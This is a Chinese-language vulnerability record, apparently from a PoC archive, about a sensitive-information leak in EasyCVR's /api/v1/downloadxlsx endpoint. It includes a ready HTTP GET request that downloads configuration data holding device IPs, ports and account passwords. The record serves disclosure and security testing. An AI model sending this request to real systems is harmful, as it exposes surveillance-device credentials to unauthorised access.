---
title: EasyCVR /api/v1/downloadxlsx 敏感信息泄露漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: EasyCVR
published: '2023-09-05'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c19e6ce4-8124-4cf4-bb51-0639fe5567dc
biupoc_url: https://poc.biu.life/ti/z0-usY312Qs8gg5HIc5LCxSnb85YFQKJ7O0QZb47QuJ5CTd839DfCHH9pQMMYMJcfp1PPIJQTYGo9g4dej_urMOVrs_bvgN8e-cFd75qpuA
references:
- https://cn-sec.com/archives/3828689.html
- https://cn-sec.com/archives/3826250.html
- https://bdziyi.com/65917/
- https://www.gm7.org/archives/32778
---

# EasyCVR /api/v1/downloadxlsx 敏感信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/z0-usY312Qs8gg5HIc5LCxSnb85YFQKJ7O0QZb47QuJ5CTd839DfCHH9pQMMYMJcfp1PPIJQTYGo9g4dej_urMOVrs_bvgN8e-cFd75qpuA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：EasyCVR
- **收录日期**：2023-09-05
- **PoC 状态**：Public

## 描述

EasyCVR /api/v1/downloadxlsx 存在敏感信息泄露漏洞，攻击者可利用该漏洞下载配置文件获取设备的敏感信息，包括不限于设备的IP，端口，账号密码等。

## PoC

```http
GET /api/v1/downloadxlsx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2023/2023_easycvr-api-v1-downloadxlsx-敏感信息泄露漏洞.http`](../../pocs/2023/2023_easycvr-api-v1-downloadxlsx-敏感信息泄露漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c19e6ce4-8124-4cf4-bb51-0639fe5567dc
- https://cn-sec.com/archives/3828689.html
- https://cn-sec.com/archives/3826250.html
- https://bdziyi.com/65917/
- https://www.gm7.org/archives/32778
